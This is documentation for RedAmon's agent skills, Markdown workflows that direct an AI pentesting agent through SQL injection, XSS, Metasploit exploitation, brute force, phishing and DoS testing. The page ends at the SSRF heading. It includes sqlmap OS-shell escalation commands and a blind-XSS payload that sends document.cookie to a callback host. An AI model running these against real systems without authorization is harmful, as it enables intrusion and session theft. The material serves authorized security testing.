<!-- canonical-banner -->
> 📖 **Canonical version:** read this page on the official docs site — **[https://www.redamon.org/docs/agent-skills](https://www.redamon.org/docs/agent-skills)**. The GitHub wiki is a mirror.
<!-- canonical-banner -->

# Agent Skills

<a href="https://www.redamon.org/how-the-agent-works"><img height="30" src="https://img.shields.io/badge/%E2%96%B6_Interactive_Walkthrough-Inside_RedAmon_Agent-A01025?style=for-the-badge&labelColor=000000" alt="Interactive walkthrough: Inside RedAmon Agent"/></a>

RedAmon uses **agent skills** to guide the AI agent through specific exploitation workflows. Each skill defines the tools, workflow steps, and phase-specific behavior the agent follows when executing an attack. Skills are divided into two categories: **built-in skills** (shipped with RedAmon) and **user skills** (custom `.md` files you upload).

---

## Table of Contents

1. [Overview](#overview)
2. [User Agent Skills](#user-agent-skills)
   - [Uploading a New Skill](#uploading-a-new-skill)
   - [Writing a Skill File](#writing-a-skill-file)
   - [Enabling Skills per Project](#enabling-skills-per-project)
3. [How Classification Works](#how-classification-works)
   - [Classification Badge](#classification-badge)
4. [Plugin skill versions](#plugin-skill-versions)
5. [Built-in Skills](#built-in-skills)
   - [CVE (MSF)](#cve-msf)
   - [SQL Injection](#sql-injection)
   - [Cross-Site Scripting (XSS)](#cross-site-scripting-xss)
   - [Server-Side Request Forgery (SSRF)](#server-side-request-forgery-ssrf)
   - [Remote Code Execution (RCE)](#remote-code-execution-rce)
   - [Insecure Deserialization](#insecure-deserialization)
   - [Path Traversal / LFI / RFI](#path-traversal--lfi--rfi)
   - [Broken Access Control](#broken-access-control)
   - [Hydra Credential Testing](#hydra-credential-testing)
   - [Social Engineering Simulation](#social-engineering-simulation)
   - [Availability Testing](#availability-testing)
5. [Unclassified Fallback](#unclassified-fallback)

---

## Agent Skills vs Chat Skills

RedAmon also has a separate **Chat Skills** system for on-demand reference injection via `/skill` in the chat. If you are looking for that, see [Chat Skills](Chat-Skills).

**Quick distinction:**
- **Agent Skills** (this page) = phase-aware attack workflows that drive classification and tool routing. The agent follows them step by step.
- **Chat Skills** = tactical reference docs (tool playbooks, vulnerability guides) injected on the fly when you need them. They do not affect classification.

For a full comparison table, see [Chat Skills > Complete Skill System Comparison](Chat-Skills#complete-skill-system-comparison).

---

## Overview

The agent supports two types of agent skills:

| Type | Skills | Description |
|------|--------|-------------|
| **Built-in** | CVE (MSF), SQL Injection, Cross-Site Scripting, SSRF, RCE, Insecure Deserialization, Path Traversal / LFI / RFI, Broken Access Control, HTTP Request Smuggling / Desync, XXE, Cryptographic Attacks, Credential Testing, Social Engineering Simulation, Availability Testing | Ship with RedAmon. The agent has built-in knowledge of these workflows -- no `.md` file is needed. |
| **User** | Any custom skill you upload | Custom `.md` files that define reconnaissance, exploitation, and post-exploitation steps for any technique (XXE, mass assignment, IDOR, subdomain takeover, etc.). |

| # | Skill | Badge | Classification Key | Type |
|---|-------|-------|--------------------|------|
| 1 | **CVE (MSF)** | CVE/MSF (orange) | `cve_exploit` | Built-in (default OFF) |
| 2 | **SQL Injection** | SQLi (cyan) | `sql_injection` | Built-in |
| 3 | **Cross-Site Scripting** | XSS (green) | `xss` | Built-in |
| 4 | **Server-Side Request Forgery** | SSRF (orange) | `ssrf` | Built-in |
| 5 | **Remote Code Execution** | RCE (rose) | `rce` | Built-in |
| 6 | **Insecure Deserialization** | DESER (amber) | `deserialization` | Built-in (default OFF) |
| 7 | **Path Traversal / LFI / RFI** | PATH (teal) | `path_traversal` | Built-in |
| 8 | **Broken Access Control** | AUTHZ (indigo) | `access_control` | Built-in |
| 9 | **HTTP Request Smuggling / Desync** | DESYNC (lime) | `http_request_smuggling` | Built-in (default OFF) |
| 10 | **XML External Entity (XXE)** | XXE (teal) | `xxe` | Built-in |
| 11 | **Cryptographic Attacks** | CRYPT (violet) | `crypto_attack` | Built-in |
| 12 | **Hydra Credential Testing** | BRUTE (purple) | `brute_force_credential_guess` | Built-in (default OFF) |
| 13 | **Social Engineering Simulation** | PHISH (pink) | `phishing_social_engineering` | Built-in (default OFF) |
| 14 | **Availability Testing** | DoS (red) | `denial_of_service` | Built-in (default OFF) |
| 15 | **User Skills** | SKILL (blue) | `user_skill:<id>` | User |
| 16 | **Unclassified Fallback** | grey | `<term>-unclassified` | Automatic |

Each skill provides **workflow prompts** that guide the agent step by step. The unclassified fallback is used when no skill matches — the agent uses all available tools generically.

---

## User Agent Skills

User agent skills let you teach the agent **custom attack workflows** that go beyond the built-in CVE/credential-testing/social-engineering paths. Each skill is a Markdown (`.md`) file that describes the complete attack workflow — from reconnaissance through exploitation to post-exploitation.

**Key difference from built-in skills**: The agent has no prior knowledge of your custom skill. The `.md` content is injected directly into the agent's prompt in **all three phases** (informational, exploitation, post-exploitation), so the agent sees your instructions throughout the entire session.

Each user skill has an optional **description** field — a short summary (1-2 sentences) that tells the Intent Router what the skill is about. This is used for classification instead of truncating the skill content, saving tokens and improving accuracy. You can add or edit descriptions from Global Settings.

### Uploading a New Skill

User agent skills are uploaded from **Global Settings** (`/settings`) under **Agent Skills**, from a project's **Agent Skills** tab (the *User Agent Skills* section), and from the chat's **Agent Skills** window. All three open the same review dialog.

<!-- Screenshot: global-settings-attack-skills.png — The Global Settings Agent Skills section: Import from Community, Upload Batch and Upload Skill, the search box with the "N of 1000" counter, and the first skills -->
![Global Settings — Agent Skills, with Upload Skill, Upload Batch, search and the N of 1000 counter](images/global-settings-attack-skills.png)

**Steps:**

1. Navigate to **Global Settings** (gear icon in the top bar, far right) and open **Agent Skills**, or open a project's Agent Skills & Tradecraft tab
2. Click **Upload Skill** to pick one `.md` file, or **Upload Batch** to pick up to **50** at once
3. The review dialog lists every file with its **Name** and **Description** already filled in when the file declares them (see [Writing a Skill File](#writing-a-skill-file)). When it does not, the field is empty; **Use file name** fills the name with the file name in one click. Every field can be edited
4. Check the rows: the dialog marks a name you already use, or one used twice in the same upload, and offers a free one such as **Use "My Flow v2"**. Files that cannot be uploaded (not Markdown, empty, larger than 500 KB, past your 1,000-skill limit) are shown with the reason and left out. In a batch you can uncheck or remove a row, **Add files**, or drop more files on the file list (a file dropped anywhere else on the dialog is ignored, so a stray drop never leaves the page)
5. Click **Upload** — the skills are saved and listed in every project's Agent Skills & Tradecraft tab, **off** until you turn them on

<!-- Screenshot: agent-skills-upload-review.png — The review dialog for six files: names read from frontmatter and from a heading, a name used twice in the upload and one already taken (each with a free suggestion), a file that needs a name, and a .txt file that cannot be uploaded -->
![The upload review dialog: each file's name and description with their source, a name used twice and one already taken with a free suggestion, Generate missing with AI and its model line](images/agent-skills-upload-review.png)

**All or nothing.** A batch is saved whole or not at all: if any row is refused (for example another tab took one of the names a moment ago, or a file holds bytes that are not valid text: "The file is not text."), nothing is saved, the refused rows are marked with the reason, and the dialog stays open so you can fix them and upload again.

**Generate with AI.** **Generate missing with AI** (**Generate with AI** for a single file) writes every empty name and description; it never changes a field that already has a value, nor one you type while it runs, and a row you uncheck while it runs is not sent. It saves nothing: you review the result and press Upload. It runs on your own **Skill names & descriptions** model ([Models by feature](Global-Settings#models-by-feature)); the first time, it asks you to choose one. A file that contains a key or token (an AWS key, a JWT, a private key...) is **never sent to the model**: its row says so, and you type its name and description yourself. The model is also shown the batch's other names, so it does not reuse them; a name that looks like a key or token is left out of that list too.

**Turn them on in this project.** In a project's Agent Skills & Tradecraft tab and in the chat's Agent Skills & Tradecraft window, the dialog can switch the new skills on for that project (checked by default, it shows how many of the project's 20 slots are free). With a saved project they are switched on **at once**, as part of the upload, up to the 20-skill limit; any left off are named in a warning. A skill turned on reaches a running chat from its next message. In the new-project form they are saved with the project when you create it.

**Limits.** You can keep up to **1,000** skills (the list shows "N of 1000" and has a search over names and descriptions). Names are **unique** among your skills, ignoring case and spacing ("My Flow" and "my  flow" are the same name), and at most 100 characters. Skills that already share a name from before this rule are flagged "Same name as another skill — rename one". Each skill's text is at most 500 KB, and one batch is at most 50 files and 8 MB. A description is at most 500 characters and is stored as one line.

You can delete skills from Global Settings. Deleting a skill automatically removes it from all project configurations, together with any plugin proposals for it still waiting for review.

### Editing a Skill Name or Description

Each skill in the Global Settings list has a **pencil icon** (edit) button. Click it to rename the skill or update its description — the short summary the Intent Router uses to decide when to select this skill. Without a description, the first 500 characters of the markdown content are used as a fallback. When the name or the description is empty, **Generate with AI** writes it from the skill's text; it fills only the empty field, and nothing is saved until you press **Save**. If you close the dialog while it runs, its answer is discarded. A skill named before the 100-character limit can still generate its description; the dialog then marks the name as too long, and **Save** needs it shortened.

A rename changes only the skill's name in RedAmon: the file's own frontmatter is kept as it was uploaded, and **Download** returns that file unchanged. After the upload, RedAmon's name and description are the ones the agent uses.

### Writing a Skill File

A skill file can declare its own name and description in a **frontmatter** block at the very top, between `---` lines. The upload dialog reads it and fills the fields:

```markdown
---
name: GraphQL Introspection Abuse
description: >
  GraphQL API testing: recover the schema with introspection or field suggestions,
  then probe batching, aliasing and object-level authorization with graphql-cop and curl.
---
# GraphQL Introspection Abuse

## When to Classify Here
...
```

- **Name:** the frontmatter `name` (an empty value, `~` or `null` counts as none), else the file's first `#` heading, else empty (Generate with AI or **Use file name** can fill it).
- **Description:** the frontmatter `description` only, kept to one line. Write it for the Intent Router: the technique, the target surface and the main tools. Without one, the router reads the first 500 characters of the skill.
- Plain, quoted (`'...'`, `"..."`) and folded (`>`) or literal (`|`) values work; other keys are ignored. The block stays in the stored file: the agent reads it as part of the text.

A skill `.md` file should contain:

1. **When to Classify Here** — Keywords and scenarios that trigger this skill (helps the LLM classify correctly)
2. **Phase 1: Reconnaissance (Informational)** — What to discover before exploitation (injection surfaces, technology stack, parameters)
3. **Phase 2: Exploitation** — Step-by-step attack workflow with tool commands
4. **Phase 3: Post-Exploitation** _(optional)_ — What to do after a successful exploit (data extraction, privilege escalation)
5. **Reporting Guidelines** — What to include in findings
6. **Important Notes** — Guardrails, flags, limits

**Example — SQL Injection skill:**

```markdown
# SQL Injection Attack Skill

## When to Classify Here
Use this skill when the user requests testing for SQL injection vulnerabilities, including:
- Testing web application forms, URL parameters, or API endpoints for SQLi
- Exploiting known SQL injection points
- Extracting data from databases via injection

## Workflow

### Phase 1: Reconnaissance (Informational)
1. **Identify injection surfaces** — Use `query_graph` to find web applications,
   HTTP services, and known endpoints on the target.
2. **Discover parameters** — Use `kali_shell` to run directory/parameter discovery:
   ```
   katana -u http://<target> -d 2 -jc -o urls.txt
   ```
3. **Check technology stack** — Identify the backend database from service banners
   or known stack info in the graph.

Once surfaces are identified, **request transition to exploitation phase**.

### Phase 2: Exploitation
1. **Automated scan with sqlmap**:
   ```
   sqlmap -u "http://<target>/page?id=1" --batch --level=3 --risk=2 --random-agent
   ```
2. **Manual verification** — For confirmed injection points:
   ```
   sqlmap -u "<url>" -p <param> --dbs --batch
   sqlmap -u "<url>" -p <param> -D <database> --tables --batch
   ```

## Reporting Guidelines
- Endpoint and parameter, injection type, database type, impact demonstration

## Important Notes
- Always use `--batch` with sqlmap to avoid interactive prompts
- Do NOT dump entire databases — extract only enough to prove the vulnerability
```

The agent reads this file verbatim in its system prompt and follows the steps for each phase.

### Example Skill Files

Download these ready-to-upload skill files as starting templates:

- **[SQL Injection Skill](docs/sql-injection-skill.md)** — sqlmap-based workflow covering parameter discovery, automated scanning, database enumeration, and post-exploitation (OS shell, file read)
- **[Cross-Site Scripting (XSS) Skill](docs/xss-skill.md)** — reflected, stored, and DOM-based XSS testing with WAF bypass techniques and impact demonstration

Upload them with **Upload Skill** or **Upload Batch** in **Global Settings > Agent Skills** or a project's Agent Skills & Tradecraft tab, or use them as templates to write your own.

### Community Skills

A growing collection of ready-to-use attack skill files contributed by the community. Each one is a battle-tested `.md` workflow you can upload directly via **Global Settings > Agent Skills** (or a project's Agent Skills & Tradecraft tab), one at a time or in a batch, and start using immediately. **Import from Community** brings in the whole catalog at once.

> Looking for community **Chat Skills** (reference docs, tool guides)? See [Chat Skills > Community Chat Skills](Chat-Skills#community-chat-skills).

| Skill | Author | Focus | Highlights |
|-------|--------|-------|------------|
| **[API Security Testing](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/api_testing.md)** | [@Shafranpackeer](https://github.com/Shafranpackeer) | API auth and authz: JWT, GraphQL, REST 401/403 bypass, BOLA, version drift | JWT alg-confusion / kid-jku-x5u / secret cracking / claim tampering, GraphQL introspection recovery (clairvoyance) + IDOR + batching, jwt_tool/graphql-cop/graphqlmap, OWASP API Top 10 mapping, routes deep authz to the dedicated skills |
| **[XSS Exploitation](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/xss_exploitation.md)** | [@Shafranpackeer](https://github.com/Shafranpackeer) | Reflected, stored, DOM-based and blind XSS | Context classification table, context-matched payloads, CSP and WAF bypass ladders, mutation XSS vs DOMPurify, dalfox, playwright-confirmed DOM sinks (replaces the built-in `xss` when imported) |
| **[SQL Injection Exploitation](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/sqli_exploitation.md)** | [@Shafranpackeer](https://github.com/Shafranpackeer) | Advanced SQL injection beyond sqlmap | Manual DBMS fingerprinting, boolean/time/error/UNION extraction, OAST exfiltration, WAF and filter evasion, second-order and JSON/header sinks (replaces the built-in `sql_injection` when imported) |
| **[Authentication and Session Attacks](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/auth_session_attacks.md)** | [@Shafranpackeer](https://github.com/Shafranpackeer) | OAuth/OIDC flow abuse, session lifecycle, MFA bypass | redirect_uri / state / PKCE / implicit-flow theft, session fixation and missing invalidation, cookie-flag and scope gaps, OTP brute-force and flow-skip, playwright-driven consent and token capture |
| **[HTTP Request Smuggling](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/request_smuggling.md)** | [@Shafranpackeer](https://github.com/Shafranpackeer) | CL.TE/TE.CL/TE.TE and HTTP/2 downgrade (H2.CL/H2.TE) desync | Self-targeting timing + differential-response oracles, smuggler/h2csmuggler, front-end control bypass, response-queue and cache poisoning, request tunneling (replaces the built-in `http_request_smuggling` when imported) |
| **[Broken Access Control](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/broken_access_control.md)** | [@Shafranpackeer](https://github.com/Shafranpackeer) | Structured access-control audit across every boundary dimension | Privilege-boundary map, two-identity differential harness, vertical/horizontal escalation, forced browsing, workflow-state and client-side-enforcement bypass; routes findings to idor_bola / bfla / mass_assignment (replaces the built-in `access_control` when imported) |
| **[SSRF Exploitation](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/ssrf_exploitation.md)** | [@Shafranpackeer](https://github.com/Shafranpackeer) | Server-Side Request Forgery: OOB confirm, cloud metadata, internal reach, protocol smuggling | interactsh oracle, AWS IMDSv1/IMDSv2 + GCP/Azure metadata, internal port scan, loopback/DNS-rebinding/redirect/parser-confusion bypass, gopher/dict/file schemes (replaces the built-in `ssrf` when imported) |
| **[Path Traversal](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/path_traversal.md)** | [@Shafranpackeer](https://github.com/Shafranpackeer) | Path traversal and LFI: file read, wrappers, LFI-to-RCE, arbitrary write | Encoding/filter bypass ladder, known-safe-file confirmation, php://filter source exfil, log/session poisoning to RCE, single reversible-write proof (replaces the built-in `path_traversal` when imported) |
| **[XXE](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/xxe.md)** | [@samugit83](https://github.com/samugit83) | XML External Entity: file disclosure, SSRF, blind OOB DTD, XInclude, XSLT, SVG/OOXML uploads | Parameter-entity exfil, SOAP/SAML/RSS surfaces, cloud metadata pivots |
| **[Broken Function-Level Authorization (BFLA)](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/bfla_exploitation.md)** | [@samugit83](https://github.com/samugit83) | Action-level authorization bypass: vertical privilege escalation, transport drift across REST / GraphQL / gRPC / WebSocket, gateway header trust, route shadowing, content-type parser confusion, background-job replay | Actor x action matrix, verb / version / transport bypass exhaustion, identity-header tampering, persisted-query and per-message authz tests, OWASP-aligned 4-tier proof framework |
| **[Server-Side Template Injection (SSTI)](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/ssti.md)** | [@samugit83](https://github.com/samugit83) | Black-box template-engine fingerprinting + sandbox escape across Jinja2, Twig, Freemarker, Velocity, EJS, Thymeleaf, Smarty, Mako, Pebble, Handlebars, Pug | Per-engine confirmation oracles, polyglot probes, sandbox-escape gadgets, OAST oracle for blind SSTI, sstimap fallback for long workflows |
| **[Insecure Deserialization](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/insecure_deserialization.md)** | [@samugit83](https://github.com/samugit83) | Java/PHP/Python/.NET/Ruby gadget chains via ysoserial, phpggc, pickle, BinaryFormatter, Marshal | URLDNS oracle, Apache Shiro key-bruteforce, PHAR JPG polyglots, Jackson/FastJSON typing, Rails Marshal cookies |
| **[IDOR / BOLA Exploitation](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/idor_bola_exploitation.md)** | [@samugit83](https://github.com/samugit83) | Object-level authz (IDOR, BOLA, cross-tenant) via two-identity swap across REST, GraphQL, batch, jobs, signed URLs | Subject x object x action matrix, Relay node ID swap, response-diff oracle for blind enumeration, race-window ID flip |
| **[Mass Assignment](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/mass_assignment.md)** | [@samugit83](https://github.com/samugit83) | Privileged-field injection, ownership takeover, feature-gate and billing tampering across REST, GraphQL, JSON Patch, multipart, and batch writes | Per-resource sensitive-field dictionary via arjun, shape and Content-Type rotation, GraphQL input overpost with re-read, race-window normalization, capability proof step |
| **[Subdomain Takeover](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/subdomain_takeover.md)** | [@samugit83](https://github.com/samugit83) | Dangling CNAME / orphaned NS / dangling MX / unverified provider claim across S3, GitHub Pages, Heroku, Vercel, Netlify, Azure, CloudFront, Fastly, Shopify and ~80 more | subzy + nuclei takeover corpus + manual fingerprint table, NS-delegation reclaim, OAuth redirect / cookie-Domain / CSP trust-chain proof, CT log evidence, scoped cache-poisoning chain |
| **[Insecure File Uploads](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/insecure_file_uploads.md)** | [@samugit83](https://github.com/samugit83) | Web shells, SVG/HTML stored XSS, magic-byte and config-drop bypass, ImageMagick/Ghostscript/ExifTool toolchain abuse, zip slip and zip bombs, presigned-URL tampering, resumable-finalize swaps, AV processing-race | Polyglot crafting via execute_code, .htaccess / .user.ini / web.config drops, S3 POST policy bypass, tus and S3 multipart late-stage swap, EICAR + processor-latency race oracle, header-driven inline render, real-browser playwright XSS proof |

**How to use:** Click any skill above, download the `.md` file, then upload it with **Upload Skill** (or several with **Upload Batch**) in **Global Settings** (`/settings`) → **Agent Skills**, or in a project's Agent Skills & Tradecraft tab. Skills are stored per user -- each user uploads and manages their own set of skills. Once uploaded, the skill becomes available as a toggle in all project settings, and the agent will follow its workflow step by step during pentest sessions.

#### Share Your Skills with the Community

Built a custom attack skill that works well? Share it! The community grows stronger when pentesters contribute their field-tested workflows.

**How to contribute:**

1. Create your `.md` skill file following the [Writing a Skill File](#writing-a-skill-file) format above
2. Test it in your RedAmon instance by uploading it via Global Settings
3. Once you are happy with the results, fork the repo and add your `.md` file to the [`agentic/community-skills/`](https://github.com/samugit83/redamon/tree/master/agentic/community-skills) folder
4. Open a Pull Request with a short description of what the skill covers and what tools it uses

Every contribution helps the community tackle new attack surfaces faster. Whether it is a niche technique like WebSocket hijacking or a comprehensive methodology like cloud pentesting, your workflow can save other pentesters hours of prompt engineering.

### Enabling Skills per Project

Each project can independently enable or disable any combination of built-in and user skills. This is configured in the project's **Agent Skills** tab (Tab 13 in the project form).

<!-- Screenshot: project-settings-attack-skills.png — The User Agent Skills section of a project's Agent Skills & Tradecraft tab: Upload Skill, Upload Batch and Import from Community, the search box, the "Enabled only" filter, the "N of 20 enabled" counter and the skill toggles -->
![Project Settings — Agent Skills tab, User Agent Skills section with its upload buttons, search, Enabled only and the N of 20 enabled counter](images/project-settings-attack-skills.png)

**Behavior:**
- **Upload Skill**, **Upload Batch** and **Import from Community** in the section header add skills from here, and can turn the new ones on for this project in the same step (see [Uploading a New Skill](#uploading-a-new-skill))
- **A user skill is off until you turn it on** in a project: a new skill starts off everywhere, and the agent, the chat's skills tooltip and this tab always agree on what is on. (When this rule arrived, skills you had never toggled were turned on explicitly in your existing projects, so nothing that ran before stopped.)
- **At most 20 of your skills can be on in one project** (the tab shows "N of 20 enabled"; the 21st toggle is disabled until you turn one off). Search and an "Enabled only" filter help with a long list.
- **Toggle OFF** to exclude a skill from classification for that project
- **If no user skills exist**, a link to Global Settings is shown so you can upload one
- Disabled skills are excluded from the classification candidates — the agent will never select them
- **Applying a preset keeps your own skills' toggles**, unless the preset itself names them

---

## How Classification Works

When you send a message to the agent, the **Intent Router** (an LLM classification step) runs once at the start of each new objective. It analyzes your request and determines:

1. **Phase**: Is this informational (reconnaissance) or exploitation (active attack)?
2. **Agent skill**: Which skill matches the request?

The classification considers **all enabled skills** for the current project — both built-in and user. To minimize token usage, the classification prompt uses **lightweight summaries** rather than full workflow details: built-in skills use short keyword-based descriptions, and user skills use the `description` field (or the first 500 characters of content as fallback):

```
User request
    │
    ├── Mentions SQL injection, SQLi, sqlmap, database dump, union/blind injection?
    │   └── sql_injection
    │
    ├── Mentions XSS, cross-site scripting, DOM sinks, dalfox, blind XSS, CSP bypass?
    │   └── xss
    │
    ├── Mentions SSRF, internal request, IMDS / cloud metadata, gopher, DNS rebinding?
    │   └── ssrf
    │
    ├── Mentions RCE, command injection, SSTI, deserialization, ysoserial, Log4Shell?
    │   └── rce
    │
    ├── Mentions path traversal, LFI / RFI, ../, php://filter, log poisoning, Zip Slip?
    │   └── path_traversal
    │
    ├── Mentions CVE ID, vulnerability, or exploit module?
    │   └── cve_exploit
    │
    ├── Mentions password, brute force, credentials, wordlist?
    │   └── brute_force_credential_guess
    │
    ├── Mentions phishing, payload, malicious document, msfvenom?
    │   └── phishing_social_engineering
    │
    ├── Mentions DoS, denial of service, flooding, crash?
    │   └── denial_of_service
    │
    ├── Matches a user skill's description (or content preview)?
    │   └── user_skill:<id>  (e.g., XXE, BFLA, IDOR, mass assignment, subdomain takeover)
    │
    ├── Matches a known technique but no skill?
    │   └── <term>-unclassified  (e.g., file_upload-unclassified)
    │
    └── General recon with no specific attack intent?
        └── recon-unclassified
```

The classification determines which workflow prompts the agent sees — regardless of phase. **All built-in skills inject their full workflow** into the agent's prompt from the start of the session, so the agent has structured guidance throughout both informational and exploitation phases. **User skills inject their full `.md` content** in the same way.

### Classification Badge

Once classified, the **agent skill badge** appears in the agent drawer's status bar next to the phase indicator. It shows throughout all phases (informational, exploitation, post-exploitation).

**Hover the badge** to see a tooltip with all available skills organized by group (Built-in / User Skills), with:
- A **checkmark** on the currently classified skill
- **OFF** label on disabled skills (greyed out)

---

## Built-in Skills

Built-in skills ship with RedAmon. Each has a dedicated workflow prompt that is injected into the agent's system prompt from the start of the session, guiding the agent step by step through the attack methodology.

### CVE (MSF)

**Classification**: `cve_exploit`
**Badge**: CVE/MSF (orange)
**Tools**: `metasploit_console`, `kali_shell`, `execute_code`

Off by default in a new project: turn it on in the project's Agent Skills & Tradecraft tab (projects created before keep their setting).

The agent searches for a matching Metasploit exploit module, configures target parameters and payload (reverse/bind shell), and fires the exploit. Supports both statefull (Meterpreter session) and stateless (one-shot command) post-exploitation.

**12-Step Workflow:**

1. `search CVE-XXXX-XXXXX` — find exploit module
2. `use exploit/path/...` — load module
3. `info` — get module description
4. `show targets` — list OS/app versions
5. `show options` — display configurable params
6. `set TARGET <N>` — select target type
7. `show payloads` — list compatible payloads
8. `set CVE CVE-XXXX-XXXXX` — set CVE variant
9. `set PAYLOAD <payload>` — choose payload
10. `set RHOSTS/RPORT/SSL` — configure connection
11. `set LHOST/LPORT` (or CMD) — mode-specific options
12. `exploit` — execute

**No-Module Fallback**: When no Metasploit module exists for a CVE, the agent falls back to manual exploitation using `execute_code`, `kali_shell`, `execute_nuclei`, and `execute_curl` with PoC scripts.

---

### SQL Injection

**Classification**: `sql_injection`
**Badge**: SQLi (cyan)
**Tools**: `kali_shell` (sqlmap, interactsh-client), `execute_curl`, `execute_code`

SQL injection testing using SQLMap and manual techniques. Covers error-based, union-based, blind boolean, blind time-based, and out-of-band (OOB) DNS exfiltration via interactsh-client.

**7-Step Workflow:**

1. **Target Analysis** — `execute_curl` baseline request to identify injectable parameters, technology stack, and DBMS hints
2. **SQLMap Detection** — `kali_shell` runs sqlmap with configured level/risk to detect injection points and DBMS
3. **WAF Bypass** — if WAF detected, retry with tamper scripts (space2comment, randomcase, charencode, etc.)
4. **Exploitation** — based on detected technique: error-based/union (fast), blind boolean/time-based, or OOB DNS exfiltration
5. **Long Scan Mode** — for scans exceeding 120s: background sqlmap process with polling
6. **Data Extraction** — prioritized: banner → current user → databases → tables → columns → dump
7. **Post-SQLi Escalation** — file read (`--file-read`), file write (`--file-write`), OS shell (`--os-shell`)

**OOB DNS Exfiltration**: For blind injection where time-based is too slow, the agent starts `interactsh-client` as a background process to get a registered callback domain, injects OOB payloads (DBMS-specific), and polls for DNS interactions containing exfiltrated data.

**Payload Reference**: The workflow includes static reference tables for auth bypass payloads, WAF bypass encodings, tamper scripts, and DBMS-specific error/time-based payloads.

#### Project Settings

| Setting | Default | Description |
|---------|---------|-------------|
| SQLMap Level | 1 | Injection test depth (1-5). Higher = more payloads, headers, cookies tested |
| SQLMap Risk | 1 | Payload aggressiveness (1-3). Higher = OR-based and heavy payloads |
| Tamper Scripts | _(empty)_ | Comma-separated SQLMap tamper scripts for WAF bypass (e.g., `space2comment,randomcase`) |

#### Example Workflow

> **You**: "Try SQL injection on http://target.com/login.jsp"

1. **Step 1**: Agent sends baseline request with `execute_curl`, identifies POST form with `uid`/`passw` parameters, server is Apache-Coyote (Tomcat)
2. **Phase transition**: Agent requests transition to exploitation
3. **Step 2**: Agent runs `sqlmap -u ... --data='uid=test&passw=test' -p uid --batch --random-agent --dbs`
4. **Step 4**: If sqlmap detects injection → enumerates databases, extracts tables and data
5. **Step 7**: If privileges allow → attempts file read, OS shell

---

### Cross-Site Scripting (XSS)

**Classification**: `xss`
**Badge**: XSS (green)
**Tools**: `execute_curl`, `execute_playwright`, `kali_shell` (dalfox, kxss, interactsh-client), `execute_code`, `query_graph`

End-to-end XSS testing covering reflected, stored, DOM-based, and blind XSS. The agent runs a structured discovery sweep, detects the injection context surrounding each reflected canary, picks payloads matched to that context, and proves execution with the Playwright dialog handler. Falls back to dalfox automated WAF evasion when manual payloads are filtered, and to interactsh-client OOB callbacks for stored payloads that fire only in privileged contexts (admin viewers).

**8-Step Workflow:**

1. **Reuse recon** — `query_graph` pulls existing Endpoints, Parameters, Forms, BaseURLs, and Technologies from the graph before re-discovering anything. After Step 1 the agent transitions to exploitation.
2. **Surface input vectors** — `execute_playwright` renders the target with a real browser to enumerate `<form>`, `<input>`, URL params, and inline JS sources (`location.hash`, `document.referrer`, `postMessage`, `localStorage`) that curl alone misses.
3. **Canary reflection sweep** — `execute_curl` injects the canary `rEdAm0n1337XsS` into every parameter (query, body, header, cookie) and inspects 30 chars of context around each reflection to classify it: HTML body, attribute (quoted/unquoted), JS string, JS code, CSS, URL, or DOM fragment.
4. **Per-char filter probe** — `kali_shell` runs kxss against every reflecting parameter to learn which dangerous chars (`< > " ' ( ) ;`) survive unescaped. This eliminates blind tag-spraying — if `<` is encoded but `"` is not, only attribute-breakout payloads are tried.
5. **Context-aware payload selection** — payloads are picked from the reference table matched to BOTH the detected context AND the surviving chars.
6. **DOM XSS via Playwright script mode** — installs init scripts that monkey-patch `innerHTML`, `eval`, and `document.write` to log every value passed in, then navigates with source-tainted URLs (hash/search/referrer/postMessage/localStorage).
7. **Verify execution** — Playwright `page.on("dialog", ...)` captures `alert()`/`confirm()`/`prompt()` firings — the canonical proof. Captured dialog message + URL are recorded as the PoC artifact.
8. **WAF / filter bypass via dalfox** — only triggered if Steps 4–6 fail. Runs in background mode (`dalfox url URL --silence --waf-evasion --deep-domxss --mining-dom`), polled like the SQLi long-scan pattern.

**OOB / Blind XSS Workflow** (gated on the `XSS_BLIND_CALLBACK_ENABLED` setting): identical setup pattern to the SQLi OOB workflow — `interactsh-client` runs as a background process to register a callback domain, payloads embedding `fetch('http://REGISTERED_DOMAIN/?c='+document.cookie)` are submitted into stored fields (comments, profile bios, support tickets), and the agent polls the interactsh log for `protocol: http` entries containing exfiltrated cookies.

**Payload Reference**: the workflow includes static reference tables for HTML body / attribute / JS string / JS code / URL / CSS / DOM-fragment payloads, plus polyglots (Brute Logic), a 12-row WAF bypass encoding table, and a 9-row CSP bypass shortcut table covering `unsafe-inline`, `unsafe-eval`, JSONP gadgets, nonce reuse, AngularJS template injection, and `<base>` tag hijack.

#### Project Settings

| Setting | Default | Description |
|---------|---------|-------------|
| dalfox WAF evasion | true | Allow dalfox automated WAF/filter bypass when manual payloads fail |
| Blind callback enabled | false | Allow interactsh-based blind XSS callbacks (sends data OOB to oast.fun — opt-in) |
| CSP bypass guidance | true | Include the CSP bypass reference table in the workflow prompt |

#### Example Workflow

> **You**: "Test for XSS on the search field at http://target.tld/?q=test"

1. **Step 1**: Agent runs `query_graph` for endpoints/parameters on `target.tld`, finds `/search?q=` already mapped from recon
2. **Phase transition**: Agent requests transition to exploitation
3. **Step 3**: Agent injects canary into every discovered parameter; canary reflects unescaped inside `<h2>Results for "..."</h2>` → HTML body context
4. **Step 3b**: kxss reports `[" ' < > $ | ( ) ` : ; { }]` survive unfiltered → tag injection works
5. **Step 4**: Picks `<svg onload=alert("PROOF")>` from the HTML body payload list
6. **Step 6**: Playwright dialog handler captures `dialog (alert): PROOF` → XSS confirmed
7. **Completion**: Reports the URL + payload + captured dialog as the proof artifact

---

### Server-Side Request Forgery (SSRF)

**Classification**: `ssrf`
**Badge**: SSRF (orange)
